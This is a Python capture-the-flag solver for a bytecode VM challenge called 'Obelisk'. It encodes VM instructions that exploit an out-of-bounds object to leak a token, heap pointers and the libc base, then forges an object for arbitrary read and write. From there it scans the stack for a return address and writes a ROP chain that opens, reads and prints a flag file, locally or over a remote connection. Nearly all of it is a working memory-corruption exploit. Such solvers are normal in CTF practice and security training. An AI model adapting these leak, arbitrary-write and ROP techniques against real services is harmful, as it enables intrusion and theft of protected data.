#!/usr/bin/env python3
"""Obelisk solver (bytecode VM pwn).

usage:
  Obelisk.py local                  # needs CF_BASE=<handout dir> (loader, binary, libc)
  Obelisk.py remote HOST PORT
  FLAG_PATH overrides /flag.txt (local tests only)
"""
import os, re, socket, struct, subprocess, sys

M64 = (1 << 64) - 1
p64 = lambda x: struct.pack("<Q", x & M64)
u64 = lambda b: struct.unpack("<Q", b)[0]

# ---- libc 2.35 (Ubuntu, sha256 fd9f1812...) and binary offsets ----
LIBC_READ, LIBC_OPEN, LIBC_WRITE = 0x114760, 0x114470, 0x114800
LIBC_ENVIRON = 0x222200
G_POP_RDI, G_POP_RSI, G_POP_RDX_R12, G_RET = 0x2a3e5, 0x2be51, 0x11f277, 0x29cd6
GOT_READ = 0x3fb8            # PIE-relative read@got
RET_LOW = 0x1b1a             # saved RIP of the VM executor (return into main)

FLAG_PATH = os.environ.get("FLAG_PATH", "/flag.txt").encode()
FLAG_RE = re.compile(rb"BYPASS_CTF\{[^}\r\n]*\}")

# ---- VM encoder: instruction = [op ^ 0x5a][a][b][c], LOADIMM adds 8 bytes ----
def ins(op, a=0, b=0, c=0):
    return bytes([(op ^ 0x5a) & 0xff, a & 0xff, b & 0xff, c & 0xff])

def loadimm(reg, val):
    return ins(9, reg) + p64(val)

NEW1 = lambda slot, capreg: ins(1, slot, capreg)          # type-1 object, cap = reg
NEW2 = lambda slot, szreg: ins(2, slot, szreg)            # type-2 heap object
WR = lambda slot, offreg, valreg: ins(3, slot, offreg, valreg)
RD = lambda dreg, slot, offreg: ins(4, dreg, slot, offreg)
REFWR = lambda slot, offreg, valreg: ins(5, slot, offreg, valreg)
REFRD = lambda dreg, slot, offreg: ins(6, dreg, slot, offreg)
META = lambda dreg, slot, field: ins(7, dreg, slot, field)
OUT = lambda reg: ins(10, reg)
IN = lambda reg: ins(11, reg)
HALT = ins(0)

N_READ, N_WRITE = 700, 140


def build_program():
    prog = b""
    # slot0: type-1 object with capacity -1 -> out-of-bounds access to the image
    prog += loadimm(0, M64) + NEW1(0, 0)
    # slot5: type-2 heap object; META leaks its ptr and ptr^token
    prog += loadimm(1, 0x100) + NEW2(5, 1)
    prog += META(2, 5, 2) + OUT(2)
    prog += META(3, 5, 3) + OUT(3)
    # OOB read of read@got through slot0 -> libc base
    prog += loadimm(4, (GOT_READ - 0x4100) & M64) + RD(2, 0, 4) + OUT(2)
    # forge slot3: type 2, size -1, ptr 0, integrity = token (token fed by driver)
    prog += IN(0)
    prog += loadimm(1, 0x100) + loadimm(2, 2) + WR(0, 1, 2)
    prog += loadimm(1, 0x108) + loadimm(2, M64) + WR(0, 1, 2)
    prog += loadimm(1, 0x110) + loadimm(2, 0) + WR(0, 1, 2)
    prog += loadimm(1, 0x118) + WR(0, 1, 0)
    # generic absolute read: IN addr, REFRD, OUT
    for _ in range(N_READ):
        prog += IN(1) + REFRD(2, 3, 1) + OUT(2)
    # generic absolute write: IN addr, IN value, REFWR
    for _ in range(N_WRITE):
        prog += IN(1) + IN(2) + REFWR(3, 1, 2)
    return prog + HALT


class Chan:
    def __init__(self, sock=None, proc=None):
        self.sock, self.proc = sock, proc

    def send(self, data):
        if self.sock:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def recv_exact(self, n):
        buf = b""
        while len(buf) < n:
            c = self.sock.recv(n - len(buf)) if self.sock else self.proc.stdout.read(n - len(buf))
            if not c:
                raise EOFError("closed after %d/%d bytes" % (len(buf), n))
            buf += c
        return buf


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "local"
    prog = build_program()
    assert len(prog) <= 0x4000

    if mode == "remote":
        ch = Chan(sock=socket.create_connection((sys.argv[2], int(sys.argv[3])), timeout=20))
    else:
        base = os.environ.get("CF_BASE", ".")      # dir with obelisk + loader + libc
        proc = subprocess.Popen([base + "/ld-linux-x86-64.so.2", "--library-path", base,
                                 base + "/obelisk"],
                                stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                stderr=subprocess.DEVNULL)
        ch = Chan(proc=proc)

    ch.send(struct.pack("<I", len(prog)) + prog)
    ch.recv_exact(len(b"obelisk online.\n"))

    ptr = u64(ch.recv_exact(8))
    ptr_x_token = u64(ch.recv_exact(8))
    token = ptr ^ ptr_x_token
    libc = u64(ch.recv_exact(8)) - LIBC_READ
    assert libc & 0xfff == 0, "libc base not page aligned"
    ch.send(p64(token))

    def rd(addr):
        ch.send(p64(addr))
        return u64(ch.recv_exact(8))

    # environ -> envp on the stack; scan down for the saved return into main
    stack_leak = rd(libc + LIBC_ENVIRON)
    pie = ret_slot = None
    cur = (stack_leak & ~0x7) + 0x800
    for i in range(N_READ - 10):
        a = cur - 8 * i
        v = rd(a)
        if (v & 0xfff) == (RET_LOW & 0xfff):
            pie, ret_slot = v - RET_LOW, a
            break
    assert ret_slot is not None, "return address not found"
    for _ in range(N_READ - i - 2):           # consume the remaining read gadgets
        rd(stack_leak)

    # ---- ROP: open(path) -> read(fd) -> write(1); fd is 6 on the server ----
    flag_addr = pie + 0x4600
    buf_addr = pie + 0x4700
    chain = []
    if (ret_slot % 16) == 0:
        chain.append(libc + G_RET)
    chain += [libc + G_POP_RDI, flag_addr, libc + G_POP_RSI, 0,
              libc + G_POP_RDX_R12, 0, 0, libc + LIBC_OPEN]
    for i, fd in enumerate((6, 3, 7, 5, 4)):
        b = buf_addr + 0x80 * i
        chain += [libc + G_POP_RDI, fd, libc + G_POP_RSI, b,
                  libc + G_POP_RDX_R12, 0x80, 0, libc + LIBC_READ]
        chain += [libc + G_POP_RDI, 1, libc + G_POP_RSI, b,
                  libc + G_POP_RDX_R12, 0x80, 0, libc + LIBC_WRITE]

    path = FLAG_PATH + b"\0"
    path += b"\0" * ((-len(path)) % 8)
    writes = [(flag_addr + k, u64(path[k:k + 8])) for k in range(0, len(path), 8)]
    writes += [(ret_slot + 8 * i, v) for i, v in enumerate(chain)]
    assert len(writes) <= N_WRITE

    for addr, val in writes:
        ch.send(p64(addr) + p64(val))
    for _ in range(N_WRITE - len(writes)):   # harmless filler writes
        ch.send(p64(buf_addr) + p64(0))

    if ch.sock:
        ch.sock.shutdown(socket.SHUT_WR)
    out = b""
    try:
        while True:
            c = ch.sock.recv(4096) if ch.sock else ch.proc.stdout.read1(4096)
            if not c:
                break
            out += c
    except socket.timeout:
        pass

    m = FLAG_RE.search(out)
    if m:
        print(m.group(0).decode())
    else:
        sys.stderr.write("[-] flag not found, raw=%r\n" % out[:200])


if __name__ == "__main__":
    main()
